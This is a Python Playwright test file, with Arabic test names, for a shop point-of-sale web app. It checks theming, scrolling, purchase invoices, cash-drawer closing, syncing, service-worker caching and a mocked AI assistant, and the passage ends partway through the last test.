@test('الليلي: بطاقة مجلد النسخ الاحتياطي نصها وأزرارها واضحة، وعمود اليوم بالرسم باللون الأساسي (مش أزرق ثابت)')
def t_bkbar_chart(pg):
    r = pg.evaluate("""()=>{saveUI({look:'dk',pri:'#c8e65a'});V.li=true;A.tab({id:'home'});render(true);
      const lum=c=>{let m=c.match(/[0-9.]+/g).map(Number);if(c.startsWith('color('))m=m.map(x=>x*255);return .299*m[0]+.587*m[1]+.114*m[2]};
      document.getElementById('bkbar')&&document.getElementById('bkbar').remove();BK.bar();const b=document.getElementById('bkbar');
      const out=[lum(getComputedStyle(b).backgroundColor)<90,lum(getComputedStyle(b.querySelector('span')).color)>180,(()=>{const x=b.querySelector('button');return getComputedStyle(x).backgroundColor!=getComputedStyle(b.querySelectorAll('button')[1]).backgroundColor&&Math.abs(lum(getComputedStyle(x).color)-lum(getComputedStyle(x).backgroundColor))>80})()];
      const t=document.querySelector('.d35bar.td i');out.push(!/0, 122, 255/.test(getComputedStyle(t).backgroundImage+getComputedStyle(t).backgroundColor));
      b.remove();saveUI({look:''});return out}""")
    assert r == [True, True, True, True], r

@test('التمرير الناعم (Lenis): بيتحمّل من lib/ على الكمبيوتر، العجلة بتمرّر الصفحة بنعومة (مش قفزة)، وجوّا القائمة الجانبية ما بيتحرك الصفحة، وتغيير الشاشة بيوقف الحركة')
def t_lenis(pg):
    pg.set_viewport_size({'width': 1366, 'height': 700})
    pg.wait_for_function("()=>!!window.LNS", timeout=5000)
    pg.evaluate("""()=>{V.li=true;localStorage.setItem('snv','');for(let i=0;i<150;i++)put('items','ln'+i,{name:'مادة '+i,p:1,q:1});A.tab({id:'items'});V.it='';render(true);
      const d=document.createElement('div');d.id='lnpad';d.style.height='3000px';document.getElementById('main').appendChild(d);window.scrollTo(0,0);window.LNS.resize()}""")
    pg.wait_for_timeout(300)
    pg.mouse.move(700, 400); pg.mouse.wheel(0, 600); pg.wait_for_timeout(60)
    mid = pg.evaluate("()=>window.scrollY")
    pg.wait_for_timeout(1200)
    end = pg.evaluate("()=>window.scrollY")
    a = [pg.evaluate("()=>document.documentElement.classList.contains('lenis')"), 0 < mid < end, end >= 550]
    pg.evaluate("()=>snSet(true)"); pg.wait_for_timeout(500)
    y0 = pg.evaluate("()=>window.scrollY"); bx = pg.query_selector('#snv .snv-list').bounding_box()
    pg.mouse.move(bx['x'] + 50, bx['y'] + 100); pg.mouse.wheel(0, 400); pg.wait_for_timeout(700)
    a.append(pg.evaluate("()=>window.scrollY") == y0)
    pg.evaluate("()=>{snSet(false);window.scrollTo(0,0);window.LNS.scrollTo(0,{immediate:true,force:true})}"); pg.wait_for_timeout(200)
    pg.mouse.move(700, 400); pg.mouse.wheel(0, 900); pg.wait_for_timeout(50)
    pg.evaluate("()=>{const d=document.getElementById('lnpad');A.tab({id:'stock'});document.getElementById('main').appendChild(d)}")
    y1 = pg.evaluate("()=>window.scrollY"); pg.wait_for_timeout(700)
    a.append(pg.evaluate("()=>window.scrollY") == y1)
    pg.evaluate("()=>{document.getElementById('lnpad')&&document.getElementById('lnpad').remove()}")
    assert a == [True, True, True, True, True], (a, mid, end)

@test('المشتريات: شريط أوامر مرتب، بدون اقتراح إعادة الطلب، الفواتير السابقة ظاهرة مع تعديل، وحفظ التعديل بيطلب تأكيد بنافذة مرتبة')
def t_buy_screen(pg):
    r = pg.evaluate("""async()=>{V.li=true;put('items','b1',{name:'قميص شراء',price:10,cost:4,qty:0});
      put('purchases','pu1',{no:1,ts:Date.now()-864e5,sup:'',lines:[{id:'b1',n:'قميص شراء',q:3,p:4}],total:12});put('items','b1',{...D.items.b1,qty:3});
      A.tab({id:'buy'});V.pn=false;V.pv=null;render(true);const q=s=>document.querySelector(s),out=[];
      out.push([...document.querySelectorAll('#main .pbar button')].map(b=>b.dataset.a).join(),/قاربت على النفاد/.test(q('#main').textContent),q('#main').classList.contains('wide'));
      out.push(!!q('#main #pll'),!!q('#pll [data-a=puredit][data-id=pu1]'));
      q('#pll [data-a=puredit][data-id=pu1]').click();V.pc[0].q=5;q('[data-a=psave]:not([disabled])').click();
      const box=q('#m .sure');out.push(!!box,D.purchases.pu1.lines[0].q);q('#m #no').click();out.push(D.purchases.pu1.lines[0].q,!!V.pedit);
      q('[data-a=psave]:not([disabled])').click();q('#m #ok').click();out.push(D.purchases.pu1.lines[0].q,D.items.b1.qty,!!V.pedit);return out}""")
    assert r == ['pnewi,ptpl,pimp,pexp', False, True, True, True, True, 3, 3, True, 5, 5, False], r

@test('فتح البرنامج والنت بطيء: الشاشة بتضل مخفية بخلفية الثيم الليلي ولونه (مش نهاري ولا أيقونات قديمة) لحد ما كل الملفات تتحمّل، حتى لو أخذت أكثر من 4 ثواني')
def t_slow_boot(pg):
    pg.add_init_script("""if(!sessionStorage.getItem('sb1')){sessionStorage.setItem('sb1','1');localStorage.setItem('look','dk');localStorage.setItem('pri','#ff9500');localStorage.setItem('shopdata',JSON.stringify({meta:{ui:{look:'dk',pri:'#ff9500',th3:1}}}))}""")
    held = []
    pg.route('**/js-14-ui-extras.js', lambda r: held.append(r))
    pg.goto(URL, wait_until='commit'); pg.wait_for_timeout(5000)
    a = pg.evaluate("""()=>{const R=document.documentElement;return [R.classList.contains('rdy'),getComputedStyle(document.body).visibility,(c=>{let m=c.match(/[0-9.]+/g).map(Number);if(c.startsWith('color('))m=m.map(x=>x*255);return .299*m[0]+.587*m[1]+.114*m[2]<40})(getComputedStyle(R).backgroundColor),R.style.getPropertyValue('--pri'),getComputedStyle(R,'::after').content!='none']}""")
    for r in held: r.continue_()
    pg.wait_for_timeout(2500)
    b = pg.evaluate("()=>[document.documentElement.classList.contains('rdy'),getComputedStyle(document.body).visibility,typeof window.lookBox,document.documentElement.dataset.look]")
    pg.unroute('**/js-14-ui-extras.js')
    assert a == [False, 'hidden', True, '#ff9500', True] and b == [True, 'visible', 'function', 'dk'], (a, b)

@test('الأداء: خطوط Google ما بتوقّف تحميل البرنامج (بتتحمّل بالخلفية)، الخطوط اللي مش مستعملة انشالت، وصفوف القوائم الطويلة برّا الشاشة ما بتنرسم')
def t_perf_basics(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'pos'});render(true);const q=document.getElementById('q');q.value='ق';q.dispatchEvent(new Event('input',{bubbles:true}));
      const L=[...document.querySelectorAll('link[rel=stylesheet]')].filter(l=>/fonts\\.googleapis/.test(l.href));
      const row=document.querySelector('#pt .irow');
      return [L.length>0,L.every(l=>l.media=='print'||l.sheet!==null&&l.media=='all'&&l.onload!==null),L.some(l=>/IBM\\+Plex|Tajawal|Playfair/.test(l.href)),row?getComputedStyle(row).contentVisibility:'none']}""")
    assert r == [True, True, False, 'auto'], r

@test('المزامنة السريعة: لما في نسخة محلية وآخر تنزيل كامل أقل من يوم، الفتح بيجيب التغييرات بس (فاتورة جديدة وفاتورة محذوفة) بدون تنزيل كل البيانات؛ وبعد يوم بينزّل الكل')
def t_sync_quick(pg):
    r = pg.evaluate(r"""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));const now=Date.now();
      const mk=(log)=>{const q=(sel)=>{const st={sel,ops:[]};const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>{log.push(st.sel);ok(st.sel=='id,data'?{data:[],error:null}:
          {data:st.ops.some(o=>o[0]=='range'&&o[1][0]>0)?[]:[{coll:'invs',id:'b',data:{no:2,total:5},updated_at:new Date().toISOString()},{coll:'_del',id:'invs|a',data:{c:'invs',id:'a'},updated_at:new Date().toISOString()}],error:null})}:(...args)=>{st.ops.push([k,args]);return p},apply:()=>p});return p};
        return {from:()=>({select:s=>q(s)}),rpc:async()=>({data:null,error:null}),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}}};
      const run=async full=>{localStorage.setItem('sbcache',JSON.stringify({invs:{a:{no:1,total:3}},items:{x:{name:'X'}},__ts:now-3600e3}));window.__idbC=null;
        localStorage.setItem('sbfull',String(full?now-2*864e5:now-3600e3));const log=[];const R={cl:mk(log),cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;const db2=sbDb(R);let got={};
        for(const c of ['invs','items'])db2.collection(c).onSnapshot(s=>{got[c]=s.docs.map(d=>d.id).sort().join()},()=>{});await w(300);return [log.filter(x=>x=='id,data').length,log.filter(x=>/updated_at/.test(x)).length,got.invs,got.items]};
      const a=await run(false),b=await run(true);localStorage.removeItem('sbcache');localStorage.removeItem('sbfull');return [a,b]}""")
    assert r[0] == [0, 1, 'b', 'x'] and r[1][0] == 2, r

@test('فتح فوري: ملفات البرنامج من النسخة المحفوظة (ما بتنزل كل مرة)، ولما تنزل نسخة جديدة بتتنزّل كلها مع بعض وبتنحط دفعة وحدة، ونسخة التجربة ما بتنلمس')
def t_sw_cache(pg):
    import os, shutil, tempfile, threading, http.server, functools, socketserver, json as _j
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    d = tempfile.mkdtemp()
    for f in os.listdir(src):
        if f.startswith('.') or f in ('dev',): continue
        (shutil.copytree if os.path.isdir(os.path.join(src, f)) else shutil.copy)(os.path.join(src, f), os.path.join(d, f))
    os.makedirs(os.path.join(d, 'staging'), exist_ok=True); open(os.path.join(d, 'staging', 'x.txt'), 'w').write('s1')
    vj = os.path.join(d, 'version.json'); v = _j.load(open(vj, encoding='utf-8'))
    class Q(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
    srv = socketserver.ThreadingTCPServer(('localhost', 0), functools.partial(Q, directory=d)); srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start(); base = 'http://localhost:%d/' % srv.server_address[1]
    ctx = pg.context.browser.new_context(); ctx.route(lambda u: not u.startswith(base), lambda r: r.abort()); p2 = ctx.new_page()
    try:
        p2.goto(base + 'sales.html'); p2.wait_for_timeout(1500)
        p2.evaluate("async()=>{await navigator.serviceWorker.register('sw.js');await Promise.race([navigator.serviceWorker.ready,new Promise(r=>setTimeout(r,8000))])}")
        p2.reload(); p2.wait_for_timeout(1500)
        out = [p2.evaluate("()=>!!navigator.serviceWorker.controller")]
        open(os.path.join(d, 'app.css'), 'a').write('/*NEW1*/'); open(os.path.join(d, 'staging', 'x.txt'), 'w').write('s2')
        p2.reload(); p2.wait_for_timeout(1500)
        out += p2.evaluate("async()=>[(await (await fetch('app.css')).text()).includes('NEW1'),await (await fetch('staging/x.txt')).text()]")
        v['version'] += 1; open(vj, 'w', encoding='utf-8').write(_j.dumps(v))
        p2.evaluate("()=>{window.__upd=0;navigator.serviceWorker.addEventListener('message',e=>{if(e.data&&e.data.t=='upd')window.__upd=e.data.v})}")
        p2.evaluate("()=>navigator.serviceWorker.controller.postMessage('chk')"); p2.wait_for_timeout(2500)
        out += p2.evaluate("async()=>[window.__upd,(await (await fetch('app.css')).text()).includes('NEW1'),await (await caches.open('posiyad-v3')).match('./__ver').then(r=>r.text()),!!(await (await caches.open('posiyad-v3')).match('./zxing.min.js'))]")
    finally:
        ctx.close(); srv.shutdown(); shutil.rmtree(d, ignore_errors=True)
    assert out == [True, False, 's2', v['version'], True, str(v['version']), True], out

@test('إغلاق الصندوق: لما ما في مبيعات كاش (كله فيزا) الخانة بتتعبّى بالمتوقع (0) وبتقدر تغلق بعد التأكيد (v349)، ولما في كاش لازم تدخل المبلغ')
def t_close_nocash(pg):
    r = pg.evaluate("""()=>{V.li=true;for(const [k,s] of Object.entries(D.shifts))if(!s.close)put('shifts',k,{...s,close:Date.now()});
      put('shifts','sz1',{open:Date.now()-3600e3,oa:0});put('invs','vz1',{no:901,ts:Date.now()-60e3,sh:'sz1',lines:[{id:'a',q:1,p:20}],total:20,pay:{cash:0,visa:20,click:0,debt:0}});
      window.printClosing=()=>{};window.backupClose=()=>{};window.cloudBackup=()=>{};const out=[];
      A.close();const ci=document.getElementById('cnt');out.push(ci.value,document.querySelector('#dif b').textContent.trim());ci.value='';document.getElementById('ok').click();
      out.push(!!document.querySelector('#m .sure'),!!D.shifts.sz1.close);document.getElementById('ok').click();
      out.push(!!D.shifts.sz1.close,D.shifts.sz1.cnt,D.shifts.sz1.exp);
      put('shifts','sz2',{open:Date.now()-60e3,oa:0});put('invs','vz2',{no:902,ts:Date.now()-30e3,sh:'sz2',lines:[{id:'a',q:1,p:15}],total:15,pay:{cash:15,visa:0,click:0,debt:0}});
      A.close();out.push(document.getElementById('cnt').value);document.getElementById('ok').click();out.push(!!D.shifts.sz2.close);document.getElementById('no').click();return out}""")
    assert r[0] == '0' and r[2:4] == [True, False] and r[4:8] == [True, 0, 0, ''] and r[8] is False, r

@test('إغلاق الصندوق بالغلط (v349): الكاش المعدود فاضي أو صفر ← نافذة تأكيد و«رجوع» ما بيسكّر؛ وآخر صندوق انسكّر بيرجع ينفتح بـ«إعادة فتح» بفواتيره، بس إذا ما في صندوق مفتوح')
def t_box_reopen(pg):
    r = pg.evaluate("""()=>{V.li=true;for(const [k,s] of Object.entries(D.shifts))if(!s.close)put('shifts',k,{...s,close:Date.now()-7200e3});
      window.printClosing=()=>{};window.backupClose=()=>{};window.cloudBackup=()=>{};window.mgrThen=(t,cb)=>cb();const out=[];const ok=()=>document.getElementById('ok').click();
      put('shifts','sr1',{open:Date.now()-3600e3,oa:5});put('invs','vr1',{no:911,ts:Date.now()-60e3,sh:'sr1',lines:[{id:'a',q:1,p:20}],total:20,pay:{cash:20,visa:0,click:0,debt:0}});
      A.close();document.getElementById('cnt').value='0';ok();out.push(!!document.querySelector('#m .sure'),!!D.shifts.sr1.close);
      document.getElementById('no').click();out.push(!!D.shifts.sr1.close,document.getElementById('m').style.display);
      A.close();document.getElementById('cnt').value='25';ok();out.push(!!document.querySelector('#m .sure'),!!D.shifts.sr1.close);
      put('shifts','sr1',{...D.shifts.sr1});const h=document.createElement('div');h.innerHTML=box();out.push(h.querySelectorAll('[data-a=reopen]').length,h.querySelector('[data-a=reopen]')?.dataset.id);
      A.reopen({id:'sr1'});ok();const s=D.shifts.sr1;out.push(!s.close&&!s.sum&&s.cnt===undefined&&s.oa===5,curShift()&&curShift()[0],D.invs.vr1.sh);
      h.innerHTML=box();out.push(h.querySelectorAll('[data-a=reopen]').length);A.reopen({id:'sr1'});out.push(!!(document.querySelector('#m .sure')&&document.getElementById('m').style.display=='flex'));
      return out}""")
    assert r == [True, False, False, 'none', False, True, 1, 'sr1', True, 'sr1', 'sr1', 0, False], r

@test('تعديل فاتورة مشتريات قديمة: بتظهر موادها هي بس، ومادة ثانية بتنضاف من السطر الفاضي، وحذف السطر بيشيلها، والحفظ بيعدّل المخزون بالفرق (v368)')
def t_pur_edit_rows(pg):
    r = pg.evaluate("""()=>{V.li=true;window.sure=(t,m,o,cb)=>cb();for(let i=0;i<5;i++)put('items','pe'+i,{name:'مادة تعديل '+i,price:10,cost:4,qty:3,tag:900+i});
      put('purchases','pu9',{no:9,ts:Date.now()-864e5,sup:'',lines:[{id:'pe1',n:'مادة تعديل 1',q:2,p:4},{id:'pe2',n:'مادة تعديل 2',q:3,p:4}],total:20});
      A.tab({id:'buy'});V.pn=false;A.puredit({id:'pu9'});const q=s=>document.querySelector(s),out=[],typ=(s,v)=>{const x=q(s);x.value=v;x.dispatchEvent(new Event('input',{bubbles:true}))};
      const ids=()=>V.pc.map(l=>l.id).join();out.push(ids(),document.querySelectorAll('#pvb tr[data-i]').length);
      typ('#pvb [data-pn="2"]','904');q('#pac button').click();typ('#pvb [data-px=q][data-i="2"]','1');typ('#pvb [data-px=p][data-i="2"]','5');out.push(ids());
      q('[data-a=pxrm][data-i="1"]').click();out.push(ids());A.psave();const p=D.purchases.pu9;out.push(p.total,p.no,D.items.pe2.qty,D.items.pe4.qty,V.pn);return out}""")
    assert r == ['pe1,pe2', 2, 'pe1,pe2,pe4', 'pe1,pe4', 13, 9, 0, 4, False], r

@test('فاتورة المشتريات بنفس ترتيب البرنامج القديم: كل الخانات والأعمدة والأزرار بترتيبها، والشاشة معبّية الصفحة، ورقم البطاقة + Enter ثم الكمية ثم السعر بالكيبورد، وF4 بتحفظ (v368)')
def t_pur_form(pg):
    pg.set_viewport_size({'width': 1920, 'height': 950})
    a = pg.evaluate("""()=>{V.li=true;V.quiet=false;for(const k in D.purchases)delete D.purchases[k];put('items','pf1',{name:'قميص أول',code:'629001',price:20,cost:0,qty:0,tag:1047});put('items','pf2',{name:'بنطلون ثاني',code:'629002',price:20,cost:10,qty:10,tag:47});
      A.tab({id:'buy'});A.pnewi();const T=s=>[...document.querySelectorAll('#pvf '+s)].map(x=>x.textContent.trim()).join('|');const r=document.getElementById('pvf').getBoundingClientRect();
      return [T('.pvl>span'),T('thead th'),T('.pvb button'),r.width>1700,r.bottom<=innerHeight&&r.bottom>innerHeight-40,document.querySelector('.x35t b')?.textContent,document.activeElement.dataset.pn]}""")
    assert a[0] == 'رقم الفاتورة|السرية|العميل|العملة|التاريخ|الحساب|طريقة الدفع|المستودع|الفرع|ملاحظات', a
    assert a[1] == '|المادة|الكمية|الإفرادي|الإجمالي|نسبة الضريبة|قيمة الضريبة|المجموع الصافي', a
    assert a[2] == 'تفاصيل الدفع|لا ارتباطات|طباعة|⚙|إرفاق صورة|مرحّل|إضافة F4|جديد F6|تعديل F8|حذف Ctrl+Del|إغلاق Esc', a
    assert a[3] and a[4] and a[6] == '0', a
    # رقم البطاقة المطابق (47) بيطلع أول قبل 1047، والباركود بيزبط، بالكيبورد بس
    for code, q, p in (('47', '2', '12.5'), ('629001', '4', '5')):
        pg.keyboard.type(code); pg.keyboard.press('Enter'); pg.keyboard.type(q); pg.keyboard.press('Enter'); pg.keyboard.type(p); pg.keyboard.press('Enter')
    b = pg.evaluate("()=>[V.pc.map(l=>[l.id,l.q,l.p]),document.getElementById('pvnet').value,document.activeElement.dataset.pn]")
    assert b[0] == [['pf2', 2, 12.5], ['pf1', 4, 5]] and '45.000' in b[1] and b[2] == '2', b
    # تحديث من جهاز ثاني وأنت بتكتب ما بيمسح اللي بالشاشة
    pg.keyboard.type('قم'); pg.evaluate("()=>render()")
    assert pg.evaluate("()=>document.activeElement.value") == 'قم'
    pg.keyboard.press('Escape'); pg.keyboard.press('F4')
    pg.click('#m #ok')  # «رصيد موجود مسبقاً» للبنطلون (10 بالجرد) — الجواب الافتراضي: أضفها فوقه
    c = pg.evaluate("()=>{const p=Object.values(D.purchases);return [p.length,p[0]&&p[0].total,p[0]&&p[0].lines.map(l=>l.p),D.items.pf1.qty,D.items.pf1.cost,D.items.pf2.qty,V.pn,V.tab]}")
    pg.set_viewport_size({'width': 1280, 'height': 720})
    assert c == [1, 45, [12.5, 5], 4, 5, 12, False, 'buy'], c

@test('فاتورة المشتريات: الخصم والضريبة بيدخلوا بتكلفة القطعة وبيرجعوا زي ما انكتبوا بالتعديل، سعر فاضي ما بينحفظ، والخروج بدون حفظ بيسأل (v368)')
def t_pur_disc_tax(pg):
    r = pg.evaluate("""()=>{V.li=true;for(const k in D.purchases)delete D.purchases[k];put('items','dt1',{name:'أ',price:20,cost:0,qty:0,tag:1});put('items','dt2',{name:'ب',price:20,cost:0,qty:0,tag:2});
      const q=s=>document.querySelector(s),out=[],typ=(s,v)=>{const x=q(s);x.value=v;x.dispatchEvent(new Event('input',{bubbles:true}))};let asked=0;const os=window.sure;window.sure=(t,m,o,cb)=>{asked++;if(window.__y)cb()};
      A.tab({id:'buy'});A.pnewi();V.pc=[{id:'dt1',tg:1,n:'أ',q:10,p:10},{id:'dt2',tg:2,n:'ب',q:5,p:''}];render(true);
      A.psave();out.push(Object.keys(D.purchases).length);typ('#pvb [data-px=p][data-i="1"]','20');typ('#pvb [data-px=tx][data-i="0"]','16');typ('[data-ph=dp]','10');typ('[data-ph=nt]','ملاحظة');
      out.push(q('[data-ph=dv]').value,q('#pvtx').value,/194.400/.test(q('#pvnet').value));
      A.pcancel();out.push(asked,V.pn);A.psave();const [id,p]=Object.entries(D.purchases)[0];
      out.push(p.total,p.lines.map(l=>[l.p,l.p0]),p.nt,p.dv,D.items.dt1.cost,D.items.dt2.cost);
      A.puredit({id});out.push(V.pc.map(l=>l.p),q('[data-ph=dp]').value,/194.400/.test(q('#pvnet').value));
      A.pcancel();out.push(asked);
      /* حذف سطر من شاشة العرض: حصته من الخصم بتروح معه */
      window.cdel=(m,cb)=>cb();A.purldel({id,i:1});out.push(D.purchases[id].total,D.purchases[id].dv);
      /* شاشة الفواتير القديمة: الخصم ما بينطرح مرتين */
      window.__y=1;ivOpen('pur',id);V.F.nt='جديد';A.ivsave({});out.push(D.purchases[id].total,D.purchases[id].nt,!!D.purchases[id].dv);window.sure=os;V.F=null;A.tab({id:'home'});return out}""")
    assert r == [0, '20', '14.400', True, 1, True, 194.4, [[10.44, 10], [18, 20]], 'ملاحظة', 20, 10.44, 18, [10, 20], '10', True, 1, 104.4, 10, 104.4, 'جديد', False], r

@test('حذف فاتورة مشتريات كبيرة: رسالة كلمة المرور سطر واحد بدون أسماء المواد، والكميات بتنقص صح (v369)')
def t_pur_del_msg(pg):
    r = pg.evaluate("""()=>{V.li=true;const L=[];for(let i=0;i<27;i++){put('items','dm'+i,{name:'مادة طويلة الاسم '+i,price:10,cost:4,qty:i?5:30,tag:700+i});L.push({id:'dm'+i,n:'مادة طويلة الاسم '+i,q:10,p:4})}
      put('purchases','dmp',{no:77,ts:Date.now(),sup:'',lines:L,total:1080});const oc=window.cdel;let msg='';window.cdel=(t,cb)=>{msg=t;cb()};A.purdel({id:'dmp'});window.cdel=oc;
      return [msg,!!D.purchases.dmp,D.items.dm0.qty,D.items.dm1.qty]}""")
    assert r == ['حذف فاتورة #77 وسحب كمياتها من المخزون؟', False, 20, -5], r

@test('المشتريات: فتحت «تعديل» على فاتورة قديمة وطلعت بدون إلغاء ثم «فاتورة جديدة» ← بتنحفظ فاتورة جديدة برقم جديد والقديمة ما بتنلمس (حصلت 9/12 مع #27)')
def t_pur_edit_leak(pg):
    r = pg.evaluate("""()=>{V.li=true;window.sure=(t,m,o,cb)=>cb();put('items','lk1',{name:'مادة قديمة',price:10,cost:4,qty:5});put('items','lk2',{name:'بيجامة جديدة',price:20,cost:0,qty:0});
      put('purchases','pl27',{no:27,ts:Date.now()-40*864e5,sup:'',lines:[{id:'lk1',n:'مادة قديمة',q:5,p:4}],total:20});const out=[];
      const newInv=()=>{A.pnewi();V.pc=[{id:'lk2',tg:0,n:'بيجامة جديدة',q:12,p:14}];V.pp={lk2:'14'};A.psave()};
      /* 1: تعديل ← طلع لشاشة ثانية ← رجع ← فاتورة جديدة */
      A.tab({id:'buy'});A.puredit({id:'pl27'});A.tab({id:'home'});A.tab({id:'buy'});newInv();
      out.push(D.purchases.pl27.lines.length,D.items.lk1.qty,Object.values(D.purchases).filter(p=>p.lines.some(l=>l.id=='lk2')).length);
      /* 2: تعديل ← «مشتريات سابقة» بنفس الشاشة ← فاتورة جديدة */
      A.puredit({id:'pl27'});V.pn=false;render(true);newInv();out.push(D.purchases.pl27.lines.length,D.items.lk1.qty,!!V.pedit);return out}""")
    assert r == [1, 5, 1, 1, 5, False], r

@test('مشتريات: زر «استرجاع هذه النسخة» بيرجّع الفاتورة كما كانت قبل التعديل (مخزون + تكلفة) وبيعرض حفظ المواد المكتوبة فوقها كفاتورة جديدة (v301)')
def t_pur_restore(pg):
    r = pg.evaluate("""async()=>{V.li=true;const w=ms=>new Promise(r=>setTimeout(r,ms));window.sure=(t,m,o,cb)=>cb();
      put('items','rs1',{name:'مادة قديمة',price:10,cost:4,qty:5});put('items','rs2',{name:'بيجامة',price:20,cost:0,qty:0});
      put('purchases','pr27',{no:27,ts:Date.now()-40*864e5,sup:'مورد',lines:[{id:'rs1',n:'مادة قديمة',q:5,p:4}],total:20});
      A.tab({id:'buy'});A.puredit({id:'pr27'});V.pc=[{id:'rs2',tg:0,n:'بيجامة',q:12,p:14}];V.pp={rs2:'14'};A.psave();
      const o=[D.purchases.pr27.lines.length,D.items.rs1.qty,D.items.rs2.qty];
      A.pvi({id:'pr27'});render(true);const b=document.querySelector('[data-a=prestore]');o.push(!!b);b.click();await w(150);
      const p=D.purchases.pr27;o.push(p.lines.length,p.lines[0].id,p.total,p.sup,D.items.rs1.qty,D.items.rs2.qty,V.pn,!!V.pedit,V.pc.map(l=>l.id+':'+l.q).join());
      A.psave();o.push(Object.values(D.purchases).filter(x=>x.lines.some(l=>l.id=='rs2')).length,D.items.rs2.qty,D.purchases.pr27.lines.length);return o}""")
    assert r == [1, 0, 12, True, 1, 'rs1', 20, 'مورد', 5, 0, True, False, 'rs2:12', 1, 12, 1], r

@test('المشتريات قسم واحد «فواتير المشتريات»: بالقائمة الجانبية زر واحد، والشاشة فيها الأزرار + جدول الفواتير السابقة + خانة صغيرة للمواد بدون فواتير (v303)')
def t_pur_merged(pg):
    r = pg.evaluate("""()=>{V.li=true;put('items','mg1',{name:'قميص قديم',price:10,cost:4,qty:3});put('items','mg2',{name:'جاكيت جديد',tag:777,price:30,cost:0,qty:0});
      put('purchases','mp1',{no:1,ts:Date.now()-864e5,sup:'',lines:[{id:'mg1',n:'قميص قديم',q:3,p:4}],total:12});
      A.tab({id:'buy'});V.pn=false;V.pv=null;render(true);const q=s=>document.querySelector(s),qa=s=>[...document.querySelectorAll(s)];
      const sn=qa('#snv .snv-i[data-a=sngo]').filter(b=>/مشتريات/.test(b.textContent)).map(b=>b.dataset.id+':'+b.textContent.trim());
      return [sn,qa('#main .pbar button').map(b=>b.dataset.a).join(),qa('#pll [data-a=pvi]').map(b=>b.dataset.id).join(),
        !!q('#main .phm .pnf'),qa('#main .pnf li').some(l=>l.textContent=='#777 جاكيت جديد')&&!qa('#main .pnf li').some(l=>/قميص قديم/.test(l.textContent)),!!q('#main .pnf [data-a=ppend]'),!!q('#main .pwn')]}""")
    assert r == [['buy:فواتير المشتريات'], 'pnewi,ptpl,pimp,pexp', 'mp1', True, True, True, False], r

@test('كل الشاشات بعرض الشاشة (مش 900px)، وشاشة الجرد أزرارها بشريط واحد مرتب (v304)')
def t_all_wide(pg):
    r = pg.evaluate("""()=>{V.li=true;const narrow=[];
      for(const t of ['stock','rep','acc','box','cl','stk','lbl','arv','inv','imp','items','buy','set']){A.tab({id:t});render(true);if(!document.querySelector('#main').classList.contains('wide'))narrow.push(t)}
      A.tab({id:'stock'});render(true);return [narrow,[...document.querySelectorAll('#main .pbar button')].map(b=>b.dataset.a+(b.dataset.id?':'+b.dataset.id:'')).join(),document.querySelectorAll('#main [data-a=tab][data-id=stk]').length]}""")
    assert r == [[], 'tab:stk,rcon', 1], r

@test('المساعد الذكي: للمدير بس، شاشة الإعداد بدون مفتاح، الأسئلة بتمر على الأدوات، والتنفيذ (تعديل مادة) ما بيصير إلا بكبسة زر (v305)')
def t_ai(pg):
    calls = []
    def route(r):
        u = r.request.url
        if u.startswith('file:'): return r.continue_()
        if 'generativelanguage' not in u: return r.abort()
        b = json.loads(r.request.post_data or '{}'); calls.append(b)
        last = b['contents'][-1]['parts'][0]
        if 'functionResponse' in last:
            parts = [{'text': 'تمام، **جاهز**:\n\n| البند | القيمة |\n|---|---|\n| المبيعات | ' + str(last['functionResponse']['response']['result'].get('total', {}).get('sales', '')) + ' |'}]
        elif any('inlineData' in x for x in b['contents'][-1]['parts']):
            parts = [{'functionCall': {'name': 'remember', 'args': {'fact': 'الموسم الأقوى هو الشتاء'}}}]
        elif 'سعر' in last.get('text', ''):
            parts = [{'functionCall': {'name': 'update_item', 'args': {'item': '9191', 'price': 33}}}]
        else:
            parts = [{'functionCall': {'name': 'sales_summary', 'args': {'from': '2000-01-01'}}, 'thoughtSignature': 'sig1'}]
        r.fulfill(status=200, content_type='application/json', body=json.dumps({'candidates': [{'content': {'role': 'model', 'parts': parts}}]}))
    pg.route('**/*', route)
    r = pg.evaluate("""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms)),q=s=>document.querySelector(s);localStorage.removeItem('aich');localStorage.removeItem('aicp');
      V.li=true;A.tab({id:'ai'});render(true);const out=[!!q('#aik')];
      put('items','aiz',{name:'جاكيت تجربة',tag:9191,price:30,cost:12,qty:4});put('invs','aiv1',{no:9001,ts:Date.now()-3600e3,lines:[{id:'aiz',q:2,p:30,c:12}],total:60,pay:{cash:60}});
      D.meta.ai={k:'test',m:'gemini-x'};render(true);q('#aiq').value='ملخص المبيعات';A.aisend();await w(600);
      out.push(q('#ail .aim.bot table')&&q('#ail .aim.bot table').textContent.includes('60'),!!q('#ail .aim.bot b'));
      q('#aiq').value='غيّر سعر الجاكيت';await A.aisend();await w(300);
      const card=q('#ail .aicd [data-a=aido]');out.push(!!card,D.items.aiz.price);card.click();await w(100);out.push(D.items.aiz.price,!!q('#ail .aicd .ok'));
      /* رسالة صوتية (WAV صغير) ← بتنبعت للنموذج، وبعد الرد ما بتضل بالمحادثة؛ والنموذج حفظ معلومة بالذاكرة */
      const C=new OfflineAudioContext(1,8000,8000),o=C.createOscillator();o.connect(C.destination);o.start();const buf=await C.startRendering(),d=buf.getChannelData(0);
      const v=new DataView(new ArrayBuffer(44+d.length*2)),ws=(x,t)=>[...t].forEach((c,k)=>v.setUint8(x+k,c.charCodeAt(0)));ws(0,'RIFF');v.setUint32(4,36+d.length*2,true);ws(8,'WAVEfmt ');
      v.setUint32(16,16,true);v.setUint16(20,1,true);v.setUint16(22,1,true);v.setUint32(24,8000,true);v.setUint32(28,16000,true);v.setUint16(32,2,true);v.setUint16(34,16,true);ws(36,'data');v.setUint32(40,d.length*2,true);
      for(let k=0;k<d.length;k++)v.setInt16(44+k*2,d[k]*3000,true);
      await aiVoice(new Blob([v.buffer],{type:'audio/wav'}),'تجربة');await w(400);
